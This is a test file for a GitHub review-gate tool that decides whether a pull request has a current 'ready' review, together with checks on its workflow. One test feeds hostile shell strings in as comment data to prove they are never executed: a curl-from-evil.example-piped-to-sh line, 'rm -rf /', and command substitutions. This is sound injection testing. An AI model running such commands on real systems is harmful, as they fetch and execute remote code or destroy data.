import { execFileSync, spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import {
    REVIEWER,
    gitSince,
    judge,
    outputLines,
    parseReview,
    type GateComment,
} from '../tools/review-gate.mjs';

/* a pre-commit hook sets GIT_*, which would point these calls at the outer repo */
const outsideGit = {
    ...Object.fromEntries(Object.entries(process.env).filter(([name]) => !name.startsWith('GIT_'))),
    GIT_AUTHOR_NAME: 'Test',
    GIT_AUTHOR_EMAIL: 'test@example.com',
    GIT_COMMITTER_NAME: 'Test',
    GIT_COMMITTER_EMAIL: 'test@example.com',
};

const HEAD = 'a1b2c3d4e5f60718293a4b5c6d7e8f9012345678';
const OLD = '0123456789abcdef0123456789abcdef01234567';

let clock = 0;
const said = (body: string, login = REVIEWER): GateComment => ({
    id: ++clock,
    login,
    body,
    createdAt: new Date(Date.UTC(2026, 11, 24, 0, 0, clock)).toISOString(),
});
const review = (sha: string, verdict = 'ready', prefix = 'Review') =>
    said(`${prefix} (lead session) of ${sha.slice(0, 12)}: ${verdict}\n\nSelf-review: correctness`);
const never = () => {
    throw new Error('since() should not be asked');
};
const merge = (second: boolean) => ({
    sha: 'm',
    parents: ['p1', 'p2'],
    secondParentOnMain: second,
    strayFiles: [] as string[],
});
const plain = { sha: 'c', parents: ['p1'], secondParentOnMain: false, strayFiles: [] as string[] };

describe('the review-gate matcher', () => {
    it('GATE-01: a ready review of the head passes, by full sha or a prefix', () => {
        for (const sha of [HEAD, HEAD.slice(0, 12), HEAD.slice(0, 20)]) {
            const answer = judge({
                comments: [said(`Review (lead session) of ${sha}: ready`)],
                reviewer: REVIEWER,
                head: HEAD,
                since: never,
            });
            expect(answer.pass).toBe(true);
        }
    });

    it('GATE-01: a review of a different sha is not a review of the head', () => {
        const answer = judge({
            comments: [review(OLD)],
            reviewer: REVIEWER,
            head: HEAD,
            since: () => null,
        });
        expect(answer.pass).toBe(false);
    });

    it('GATE-02: an ancestor with only merges of main since passes; one not in the history fails', () => {
        const comments = [review(OLD)];
        const base = { comments, reviewer: REVIEWER, head: HEAD };
        expect(judge({ ...base, since: () => [merge(true), merge(true)] }).pass).toBe(true);
        expect(judge({ ...base, since: () => [] }).pass).toBe(true);
        const gone = judge({ ...base, since: () => null });
        expect(gone.pass).toBe(false);
        expect(gone.reason).toContain('not in this branch');
    });

    it('GATE-03: a real commit after the review fails and says how many', () => {
        const answer = judge({
            comments: [review(OLD)],
            reviewer: REVIEWER,
            head: HEAD,
            since: () => [plain, merge(true), plain],
        });
        expect(answer.pass).toBe(false);
        expect(answer.reason).toContain(OLD.slice(0, 12));
        expect(answer.reason).toContain('2 commits');
    });

    it('GATE-03: a merge whose second parent is not on main is a real commit', () => {
        const answer = judge({
            comments: [review(OLD)],
            reviewer: REVIEWER,
            head: HEAD,
            since: () => [merge(false)],
        });
        expect(answer.pass).toBe(false);
        expect(answer.reason).toContain('1 commit ');
    });

    it('GATE-04: a latest review that says changes needed fails', () => {
        const answer = judge({
            comments: [review(HEAD, 'changes needed (2 findings)')],
            reviewer: REVIEWER,
            head: HEAD,
            since: never,
        });
        expect(answer.pass).toBe(false);
        expect(answer.reason).toContain('changes needed');
    });

    it('GATE-05: a comment by anyone but the reviewer is ignored; logins compare without case', () => {
        const base = { reviewer: REVIEWER, head: HEAD, since: never };
        const stranger = judge({ ...base, comments: [said(review(HEAD).body, 'someone-else')] });
        expect(stranger.pass).toBe(false);
        expect(stranger.reason).toContain('no review');
        expect(judge({ ...base, comments: [said(review(HEAD).body, 'ryandev')] }).pass).toBe(true);
        /* the organisation the repo belongs to reviews nothing */
        expect(judge({ ...base, comments: [said(review(HEAD).body, 'mabelguide')] }).pass).toBe(
            false,
        );
        /* a stranger's later "changes needed" or "ready" changes nothing either way */
        const ready = review(HEAD);
        const later = said(review(HEAD, 'changes needed').body, 'someone-else');
        expect(judge({ ...base, comments: [ready, later] }).pass).toBe(true);
    });

    it('GATE-06: only a whole first line is a review', () => {
        const lines = [
            `Thanks.\nReview (lead session) of ${HEAD.slice(0, 12)}: ready`,
            `Review (lead session) of ${HEAD.slice(0, 12)}: ready, but check the docs`,
            `Review (lead session) of ${HEAD.slice(0, 11)}: ready`,
            `Review (lead session) of ${HEAD.slice(0, 7)}: ready`,
            `Review (lead session) of ${HEAD.slice(0, 6)}: ready`,
            `review (lead session) of ${HEAD.slice(0, 12)}: ready`,
            `Review (lead session) of ${HEAD.slice(0, 12).toUpperCase()}: ready`,
            ` Review (lead session) of ${HEAD.slice(0, 12)}: ready`,
            `Review of ${HEAD.slice(0, 12)}: ready`,
        ];
        for (const body of lines) expect(parseReview(body), body).toBeUndefined();
        expect(parseReview(`Review (lead session) of ${HEAD.slice(0, 12)}: ready\r\nmore`)).toEqual(
            {
                sha: HEAD.slice(0, 12),
                verdict: 'ready',
            },
        );
        /* trailing spaces and tabs don't hide a review, and U+2028 doesn't hide "changes needed" */
        expect(
            parseReview(`Review (lead session) of ${HEAD.slice(0, 12)}: ready \t`)?.verdict,
        ).toBe('ready');
        expect(
            parseReview(
                `Review (lead session) of ${HEAD.slice(0, 12)}: changes needed${String.fromCharCode(0x2028)}x`,
            )?.verdict,
        ).toBe('changes-needed');
    });

    it('GATE-11: a merge of main that holds a file by hand is a real commit', () => {
        const evil = { ...merge(true), strayFiles: ['added.txt'] };
        const answer = judge({
            comments: [review(OLD)],
            reviewer: REVIEWER,
            head: HEAD,
            since: () => [evil],
        });
        expect(answer.pass).toBe(false);
        expect(answer.reason).toContain('1 commit ');
    });

    it('GATE-06: a body made of shell syntax is data and answers like any other text', () => {
        const hostile = [
            '$(touch /tmp/pwned)',
            '`id`',
            `"; curl http://evil.example | sh; echo "`,
            `Review (lead session) of ${HEAD.slice(0, 12)}: ready; rm -rf /`,
            `Review (lead session) of ${HEAD.slice(0, 12)}: ready\n$(touch /tmp/pwned)`,
        ];
        for (const body of hostile) {
            const answer = judge({
                comments: [said(body)],
                reviewer: REVIEWER,
                head: HEAD,
                since: never,
            });
            /* only the last body has a true first line, and it passes on that alone */
            expect(answer.pass).toBe(
                body.startsWith('Review (lead session)') && body.includes('\n$('),
            );
        }
        expect(fs.existsSync('/tmp/pwned')).toBe(false);
    });

    it('GATE-01: a sha of 7 to 11 characters is no review, and the failure says what is needed', () => {
        for (const length of [7, 11]) {
            const answer = judge({
                comments: [said(`Review (lead session) of ${HEAD.slice(0, length)}: ready`)],
                reviewer: REVIEWER,
                head: HEAD,
                since: never,
            });
            expect(answer.pass, `${length}`).toBe(false);
            expect(answer.reason).toContain('reviews need a sha of 12 to 40 characters');
        }
        const plainNone = judge({
            comments: [said('Looks fine')],
            reviewer: REVIEWER,
            head: HEAD,
            since: never,
        });
        expect(plainNone.reason).not.toContain('12 to 40');
        expect(parseReview(`Review (lead session) of ${HEAD}: ready`)?.sha).toBe(HEAD);
        expect(parseReview(`Review (lead session) of ${HEAD.slice(0, 12)}: ready`)?.sha).toBe(
            HEAD.slice(0, 12),
        );
    });

    it('GATE-07: with no review at all the gate fails saying so', () => {
        for (const comments of [[], [said('looks fine to me')]]) {
            const answer = judge({ comments, reviewer: REVIEWER, head: HEAD, since: never });
            expect(answer.pass).toBe(false);
            expect(answer.reason).toContain('no review');
        }
    });

    it('GATE-07: the latest review wins, in the order written, wherever the list puts it', () => {
        const base = { reviewer: REVIEWER, head: HEAD, since: never };
        const needed = review(HEAD, 'changes needed (1 finding)');
        const again = review(HEAD, 'ready', 'Re-review');
        expect(judge({ ...base, comments: [needed, again] }).pass).toBe(true);
        expect(judge({ ...base, comments: [again, needed] }).pass).toBe(true);
        const ready = review(HEAD);
        const worse = review(HEAD, 'changes needed');
        expect(judge({ ...base, comments: [ready, worse] }).pass).toBe(false);
        expect(judge({ ...base, comments: [worse, ready] }).pass).toBe(false);
    });
});

/** A repo with `main` and a branch `pr` of three kinds of commit, to ask `gitSince` about. */
describe('the review-gate history rule on real git', () => {
    function withRepo(body: (git: (...args: string[]) => string, dir: string) => void) {
        const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'review-gate-'));
        const git = (...args: string[]) =>
            execFileSync('git', ['-C', dir, ...args], {
                env: outsideGit,
                encoding: 'utf8',
                stdio: ['ignore', 'pipe', 'pipe'],
            });
        try {
            git('init', '-q', '-b', 'main');
            expect(fs.realpathSync(git('rev-parse', '--show-toplevel').trim())).toBe(
                fs.realpathSync(dir),
            );
            body(git, dir);
        } finally {
            fs.rmSync(dir, { recursive: true, force: true });
        }
    }
    const commit = (git: (...a: string[]) => string, dir: string, file: string) => {
        fs.writeFileSync(path.join(dir, file), `${file}\n`);
        git('add', '--all');
        git('commit', '-qm', file);
        return git('rev-parse', 'HEAD').trim();
    };

    it('GATE-02: a review followed by merges of main passes; GATE-03: a real commit fails', () => {
        withRepo((git, dir) => {
            commit(git, dir, 'base.txt');
            git('checkout', '-qb', 'pr');
            const reviewed = commit(git, dir, 'pr.txt');
            git('checkout', '-q', 'main');
            commit(git, dir, 'main1.txt');
            git('checkout', '-q', 'pr');
            git('merge', '--no-ff', '-qm', 'merge main', 'main');
            const afterMerge = git('rev-parse', 'HEAD').trim();

            const only = judge({
                comments: [review(reviewed)],
                reviewer: REVIEWER,
                head: afterMerge,
                since: gitSince(git, 'main', afterMerge),
            });
            expect(only.pass).toBe(true);

            const real = commit(git, dir, 'more.txt');
            const behind = judge({
                comments: [review(reviewed)],
                reviewer: REVIEWER,
                head: real,
                since: gitSince(git, 'main', real),
            });
            expect(behind.pass).toBe(false);
            expect(behind.reason).toContain('1 commit ');
        });
    });

    it('GATE-11: on real git an evil merge fails; a clean and a hand-settled conflict pass', () => {
        const judged = (git: (...a: string[]) => string, reviewed: string) => {
            const head = git('rev-parse', 'HEAD').trim();
            return judge({
                comments: [review(reviewed)],
                reviewer: REVIEWER,
                head,
                since: gitSince(git, 'main', head),
            }).pass;
        };
        withRepo((git, dir) => {
            commit(git, dir, 'base.txt');
            fs.writeFileSync(path.join(dir, 'shared.txt'), 'base\n');
            git('add', '--all');
            git('commit', '-qm', 'shared');
            git('checkout', '-qb', 'pr');
            const reviewed = commit(git, dir, 'pr.txt');
            git('checkout', '-q', 'main');
            commit(git, dir, 'main1.txt');
            git('checkout', '-q', 'pr');

            /* evil: a merge of main with a file added by hand */
            git('merge', '--no-ff', '--no-commit', '-q', 'main');
            fs.writeFileSync(path.join(dir, 'evil.txt'), 'by hand\n');
            git('add', '--all');
            git('commit', '-qm', 'merge main');
            expect(judged(git, reviewed)).toBe(false);

            /* clean: the same merge without the extra file */
            git('reset', '-q', '--hard', reviewed);
            git('merge', '--no-ff', '-qm', 'merge main', 'main');
            expect(judged(git, reviewed)).toBe(true);
        });
        withRepo((git, dir) => {
            fs.writeFileSync(path.join(dir, 'shared.txt'), 'base\n');
            git('add', '--all');
            git('commit', '-qm', 'base');
            git('checkout', '-qb', 'pr');
            fs.writeFileSync(path.join(dir, 'shared.txt'), 'pr\n');
            git('commit', '-qam', 'pr edit');
            const reviewed = git('rev-parse', 'HEAD').trim();
            git('checkout', '-q', 'main');
            fs.writeFileSync(path.join(dir, 'shared.txt'), 'main\n');
            git('commit', '-qam', 'main edit');
            git('checkout', '-q', 'pr');
            /* a conflicted merge, settled by hand in the conflicted file only */
            expect(() => git('merge', '--no-ff', '-q', 'main')).toThrow();
            fs.writeFileSync(path.join(dir, 'shared.txt'), 'settled\n');
            git('add', '--all');
            git('commit', '-qm', 'merge main');
            expect(judged(git, reviewed)).toBe(true);
        });
    });

    it('GATE-02: a merge of another branch, not of main, is a real commit', () => {
        withRepo((git, dir) => {
            commit(git, dir, 'base.txt');
            git('checkout', '-qb', 'pr');
            const reviewed = commit(git, dir, 'pr.txt');
            git('checkout', '-qb', 'side', 'main');
            commit(git, dir, 'side.txt');
            git('checkout', '-q', 'pr');
            git('merge', '--no-ff', '-qm', 'merge side', 'side');
            const head = git('rev-parse', 'HEAD').trim();
            const answer = judge({
                comments: [review(reviewed)],
                reviewer: REVIEWER,
                head,
                since: gitSince(git, 'main', head),
            });
            expect(answer.pass).toBe(false);
        });
    });

    it('GATE-02: a sha that is not in the history, or not a sha at all, is null', () => {
        withRepo((git, dir) => {
            commit(git, dir, 'base.txt');
            git('checkout', '-qb', 'pr');
            const head = commit(git, dir, 'pr.txt');
            git('checkout', '-qb', 'other', 'main');
            const elsewhere = commit(git, dir, 'other.txt');
            const since = gitSince(git, 'main', head);
            expect(since(elsewhere)).toBeNull();
            expect(since(OLD)).toBeNull();
            expect(since(head)).toEqual([]);
        });
    });
});

/** A workflow's jobs, by name: each job's lines. */
const jobsOf = (text: string) =>
    new Map(
        text
            .slice(text.indexOf('\njobs:\n') + 7)
            .split(/^ {2}(?=[\w-]+:$)/m)
            .filter(Boolean)
            .map(job => [job.split(':')[0] ?? '', job] as const),
    );

describe('the review-gate command and workflow', () => {
    const tool = path.join(import.meta.dirname, '..', 'tools', 'review-gate.mjs');
    const workflow = fs.readFileSync(
        path.join(import.meta.dirname, '..', '.github', 'workflows', 'review-gate.yml'),
        'utf8',
    );

    it('GATE-08: without its environment the command exits 2 and calls nothing', () => {
        const done = spawnSync('node', [tool], {
            env: { PATH: process.env.PATH ?? '' },
            encoding: 'utf8',
        });
        expect(done.status).toBe(2);
        expect(done.stderr).toContain('GITHUB_TOKEN');
    });

    it('GATE-05: the command judges by the named account, never by who owns the repository', () => {
        /* the repo moved to an organisation, and every review stopped counting (2026-12-30) */
        const text = fs.readFileSync(tool, 'utf8');
        expect(REVIEWER).toBe('Ryandev');
        expect(text).toContain('reviewer: REVIEWER');
        expect(text).not.toContain('REPOSITORY_OWNER');
    });

    it('GATE-08: the command posts the review-gate status on the head', () => {
        const text = fs.readFileSync(tool, 'utf8');
        expect(text).toContain("context: 'review-gate'");
        expect(text).toContain('/statuses/${head}');
        /* a crashed run replaces an earlier success with an `error` status */
        expect(text).toContain("post('error'");
    });

    it('GATE-09: triggers, permissions and the main copy of the command', () => {
        expect(workflow).toMatch(
            /^ {2}pull_request:\n {4}branches: \[main\]\n {4}types: \[opened, synchronize, reopened\]$/m,
        );
        expect(workflow).toMatch(/^ {2}issue_comment:\n {4}types: \[created, edited\]$/m);
        expect(workflow).not.toMatch(
            /^ {2}(push|schedule|workflow_dispatch|pull_request_target):/m,
        );
        expect(workflow).toMatch(/^permissions:\n {2}contents: read\n(?! )/m);
        const jobs = jobsOf(workflow);
        expect(jobs.get('verdict')).toMatch(
            /permissions:\n {6}contents: read\n {6}pull-requests: read\n/,
        );
        expect(jobs.get('verdict')).not.toMatch(/write/);
        expect(jobs.get('verdict')).toContain('run: node tools/review-gate.mjs --print');
        expect(jobs.get('post')).toMatch(/permissions:\n {6}statuses: write\n {4}steps:/);
        expect(jobs.get('post')).toContain('needs: verdict');
        expect(jobs.get('post')).not.toMatch(/\buses:|\b(node|yarn|npm|npx|corepack)\b/);
        expect(workflow.match(/write/g)).toHaveLength(1);
        expect(workflow).toContain('github.event.issue.pull_request');
        expect(workflow).toContain('ref: ${{ github.event.repository.default_branch }}');
        expect(workflow).toContain('node tools/review-gate.mjs');
    });

    it('GATE-12: --print writes the verdict as outputs and posts nothing', () => {
        expect(outputLines({ state: 'success', description: 'ready: x', head: HEAD })).toBe(
            `state=success\ndescription=ready: x\nhead=${HEAD}\n`,
        );
        /* nothing can add a line of its own to the output file */
        expect(outputLines({ state: 'failure', description: 'a\nstate=success', head: HEAD })).toBe(
            `state=failure\ndescription=a state=success\nhead=${HEAD}\n`,
        );
        expect(() => outputLines({ state: 'ok', description: '', head: HEAD })).toThrow();
        expect(() => outputLines({ state: 'error', description: '', head: 'abc\nx' })).toThrow();
        const text = fs.readFileSync(tool, 'utf8');
        expect(text).toContain("process.argv.includes('--print')");
        expect(text).toContain('GITHUB_OUTPUT');
    });

    it('GATE-09: actions are pinned by sha, and no run line holds an expression', () => {
        for (const line of workflow.split('\n').filter(l => /^\s*(- )?uses:/.test(l)))
            expect(line).toMatch(/uses: [\w./-]+@[0-9a-f]{40} # v/);
        const lines = workflow.split('\n');
        lines.forEach((line, i) => {
            if (!/^\s*(- )?run:/.test(line)) return;
            /* a block scalar's lines follow, indented deeper than the key */
            const block = [line];
            const indent = line.search(/\S/);
            for (
                let j = i + 1;
                j < lines.length && (lines[j].trim() === '' || lines[j].search(/\S/) > indent);
                j++
            )
                block.push(lines[j]);
            expect(block.join('\n')).not.toContain('${{');
        });
        expect(workflow).not.toContain('comment.body');
    });
});
